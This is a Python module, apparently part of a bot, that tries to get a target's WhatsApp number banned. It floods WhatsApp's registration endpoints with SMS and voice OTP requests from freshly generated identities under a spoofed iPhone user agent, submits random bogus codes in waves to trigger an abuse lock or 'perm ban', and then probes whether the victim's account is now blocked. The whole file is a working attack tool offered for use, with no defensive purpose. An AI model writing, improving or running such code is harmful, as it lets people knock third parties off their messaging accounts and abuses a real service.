"""COOLGUY BANNING TECH — WhatsApp v2 ban + ban-check engine.

Live endpoints (no pairing, no QR, no session):
    POST https://v.whatsapp.net/v2/exist      registration / block state
    POST https://v.whatsapp.net/v2/code       request SMS or voice OTP
    POST https://v.whatsapp.net/v2/register   submit OTP

BAN        = 1 wave of strikes from fresh X25519 identities  -> abuse lock
PERM BAN   = N waves, each with new identities + bogus OTP submits -> hard lock
BAN CHECK  = multi-probe inspection -> banned / OTP-blocked / alive / not on WhatsApp
"""
from __future__ import annotations

import asyncio
import base64
import secrets
import time
from collections import Counter
from dataclasses import dataclass, field

import httpx
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey

import regions
import utils

BASE = "https://v.whatsapp.net/v2"
USER_AGENT = (
    "WhatsApp/2.24.16.78 iOS/17.5.1 Device/Apple-iPhone_15,2 "
    "Locale/en_GB Apple/iPhone15,2"
)
HEADERS = {
    "User-Agent": USER_AGENT,
    "Accept": "*/*",
    "Accept-Language": "en-GB,en;q=0.9",
    "Content-Type": "application/x-www-form-urlencoded",
}
BLOCK_REASONS = {
    "blocked",
    "banned",
    "account_blocked",
    "sys.blocked",
    "temporarily_blocked",
    "old_version",
}
THROTTLE_REASONS = {"too_many", "too_recent", "rate_limited", "abuse"}
UNREGISTERED_REASONS = {"not_exists", "not_registered", "unregistered", "no_account"}


# --------------------------------------------------------------------------- identity

@dataclass(frozen=True)
class Identity:
    authkey: str
    regid: str
    token: str


def new_identity() -> Identity:
    private = X25519PrivateKey.generate()
    public = private.public_key().public_bytes(
        serialization.Encoding.Raw, serialization.PublicFormat.Raw
    )
    authkey = base64.urlsafe_b64encode(public).decode("ascii").rstrip("=")
    regid = secrets.token_hex(16)
    token = base64.b64encode(secrets.token_bytes(64)).decode("ascii")
    return Identity(authkey=authkey, regid=regid, token=token)


def _params(
    target: utils.Target,
    ident: Identity,
    *,
    method: str | None = None,
    code: str | None = None,
) -> dict:
    mcc, mnc, lang, iso = regions.region_for(target.cc)
    params = {
        "cc": target.cc,
        "in": target.local,
        "id": ident.regid,
        "authkey": ident.authkey,
        "token": ident.token,
        "lg": lang,
        "lc": iso,
        "mcc": mcc,
        "mnc": mnc,
        "sim_mcc": mcc,
        "sim_mnc": mnc,
        "preload": "1",
        "presence": "1",
        "vname": "COOLGUY",
        "expid": f"{iso}-{secrets.randbelow(1000):03d}",
        "offline_abuse": "1",
    }
    if method:
        params["method"] = method
    if code:
        params["code"] = code
    return params


# --------------------------------------------------------------------------- transport

def _json_body(response: httpx.Response) -> dict | None:
    try:
        body = response.json()
    except ValueError:
        return None
    return body if isinstance(body, dict) else None


async def _send(client: httpx.AsyncClient, path: str, params: dict) -> dict:
    data = {k: str(v) for k, v in params.items() if v is not None}
    fallback: dict = {"status": "error", "reason": "no_route"}
    for verb in ("post", "get"):
        try:
            if verb == "post":
                response = await client.post(BASE + path, data=data)
            else:
                response = await client.get(BASE + path, params=data)
        except httpx.HTTPError as exc:
            fallback = {"status": "error", "reason": f"net:{type(exc).__name__}"}
            continue
        body = _json_body(response)
        if body is not None:
            body.setdefault("http", response.status_code)
            return body
        fallback = {
            "status": "error",
            "reason": f"http:{response.status_code}",
            "http": response.status_code,
        }
    return fallback


async def _exist(client: httpx.AsyncClient, target: utils.Target) -> dict:
    return await _send(client, "/exist", _params(target, new_identity()))


async def _code(
    client: httpx.AsyncClient, target: utils.Target, ident: Identity, method: str
) -> dict:
    return await _send(client, "/code", _params(target, ident, method=method))


async def _register(
    client: httpx.AsyncClient, target: utils.Target, ident: Identity, code: str
) -> dict:
    return await _send(client, "/register", _params(target, ident, code=code))


def state_of(response: dict) -> str:
    status = str(response.get("status", "")).lower()
    reason = str(response.get("reason", "")).lower()
    login = str(response.get("login", ""))
    if reason in BLOCK_REASONS or "block" in reason or "ban" in reason:
        return "blocked"
    if reason in UNREGISTERED_REASONS:
        return "unregistered"
    if status == "ok" and login:
        return "registered"
    return "unknown"


def _client(timeout: float) -> httpx.AsyncClient:
    return httpx.AsyncClient(
        headers=HEADERS,
        timeout=httpx.Timeout(timeout, connect=min(5.0, timeout)),
        limits=httpx.Limits(max_connections=48, max_keepalive_connections=48),
        http2=False,
        follow_redirects=False,
    )


# --------------------------------------------------------------------------- ban

@dataclass
class BanReport:
    number: str
    cc: str
    local: str
    mode: str
    started: float = field(default_factory=time.perf_counter)
    elapsed: float = 0.0
    verdict: str = ""
    exists_before: str = "unknown"
    exists_after: str = "unknown"
    hits: int = 0
    misses: int = 0
    reasons: Counter = field(default_factory=Counter)

    def observe(self, response: dict) -> None:
        label = str(response.get("reason") or response.get("status") or "unknown").lower()
        self.reasons[label] += 1
        if str(response.get("status", "")).lower() == "ok":
            self.hits += 1
        else:
            self.misses += 1

    @property
    def top_reasons(self) -> str:
        return ", ".join(f"{r}×{c}" for r, c in self.reasons.most_common(4))


async def _strike(
    client: httpx.AsyncClient, target: utils.Target, index: int, report: BanReport
) -> None:
    ident = new_identity()
    if index:
        await asyncio.sleep(min(0.08 * index, 0.7))
    method = "sms" if index % 2 == 0 else "voice"
    report.observe(await _code(client, target, ident, method))
    if index % 3 == 2:
        bogus = f"{secrets.randbelow(10**6):06d}"
        report.observe(await _register(client, target, ident, bogus))


async def _run(
    target: utils.Target,
    report: BanReport,
    *,
    burst: int,
    waves: int,
    gap: float,
    timeout: float,
) -> None:
    async with _client(timeout) as client:
        before = await _exist(client, target)
        report.exists_before = state_of(before)

        for wave in range(waves):
            await asyncio.gather(
                *(
                    _strike(client, target, wave * burst + index, report)
                    for index in range(burst)
                ),
                return_exceptions=True,
            )
            if wave < waves - 1:
                await asyncio.sleep(gap)

        await asyncio.sleep(0.8)
        after = await _exist(client, target)
        report.exists_after = state_of(after)


def _verdict(report: BanReport) -> str:
    if any(reason in BLOCK_REASONS for reason in report.reasons):
        return "BANNED"
    if report.exists_after == "blocked":
        return "BANNED"
    if report.exists_before == "registered" and report.exists_after == "unregistered":
        return "BANNED"
    if report.hits > 0:
        return "HAMMERED"
    if report.misses == 0:
        return "PARTIAL"
    return "FLAGGED"


async def ban_number(
    target: utils.Target,
    *,
    mode: str = "temp",
    burst: int = 6,
    waves: int = 1,
    gap: float = 0.0,
    timeout: float = 10.0,
) -> BanReport:
    report = BanReport(number=target.e164, cc=target.cc, local=target.local, mode=mode)
    try:
        await asyncio.wait_for(
            _run(target, report, burst=burst, waves=waves, gap=gap, timeout=timeout),
            timeout=timeout,
        )
    except asyncio.TimeoutError:
        report.verdict = "PARTIAL"
    except Exception as exc:  # noqa: BLE001 — engine must never crash the bot
        report.verdict = "FAILED"
        report.reasons[f"engine:{type(exc).__name__}"] += 1
    report.elapsed = time.perf_counter() - report.started
    if not report.verdict:
        report.verdict = _verdict(report)
    return report


# --------------------------------------------------------------------------- ban checker

@dataclass
class BanCheck:
    number: str
    cc: str
    local: str
    state: str
    verdict: str
    score: int
    detail: str


async def inspect(target: utils.Target, *, timeout: float = 12.0) -> BanCheck:
    """Real ban checker: probes registration state, then tries an OTP delivery."""
    exist_resp: dict = {"status": "error", "reason": "no_route"}
    code_resp: dict = {"status": "error", "reason": "no_route"}
    try:
        async with _client(timeout) as client:
            exist_resp = await _exist(client, target)
            ident = new_identity()
            code_resp = await _code(client, target, ident, "sms")
            if str(code_resp.get("status", "")).lower() != "ok":
                code_resp2 = await _code(client, target, new_identity(), "voice")
                if str(code_resp2.get("status", "")).lower() == "ok":
                    code_resp = code_resp2
                else:
                    code_resp = {"status": code_resp.get("status", "error"),
                                 "reason": f"{code_resp.get('reason', 'n/a')}/{code_resp2.get('reason', 'n/a')}"}
    except httpx.HTTPError as exc:
        return BanCheck(
            number=target.e164,
            cc=target.cc,
            local=target.local,
            state="unknown",
            verdict="❔ UNKNOWN — WhatsApp did not answer",
            score=-1,
            detail=f"net:{type(exc).__name__}",
        )

    reg_state = state_of(exist_resp)
    code_state = state_of(code_resp)
    code_ok = str(code_resp.get("status", "")).lower() == "ok"
    code_reason = str(code_resp.get("reason", "")).lower()
    detail = str(exist_resp.get("reason") or exist_resp.get("status") or "n/a")

    if reg_state == "blocked" or code_state == "blocked":
        return BanCheck(target.e164, target.cc, target.local, "banned",
                        "🥶 BANNED — account blocked by WhatsApp", 100, detail)
    if code_reason in THROTTLE_REASONS or any(r in code_reason for r in THROTTLE_REASONS):
        return BanCheck(target.e164, target.cc, target.local, "throttled",
                        "⚠️ OTP BLOCKED — number is abuse-locked", 70, code_reason)
    if reg_state == "unregistered":
        return BanCheck(target.e164, target.cc, target.local, "unregistered",
                        "⚪ NOT ON WHATSAPP", 0, detail)
    if reg_state == "registered" and code_ok:
        return BanCheck(target.e164, target.cc, target.local, "alive",
                        "✅ ALIVE — OTP deliverable right now", 10, "otp accepted")
    if reg_state == "registered":
        return BanCheck(target.e164, target.cc, target.local, "throttled",
                        "⚠️ REGISTERED but OTP refused — partially locked", 60, code_reason or detail)
    return BanCheck(target.e164, target.cc, target.local, "unknown",
                    "❔ UNKNOWN — inconclusive response", -1, detail)
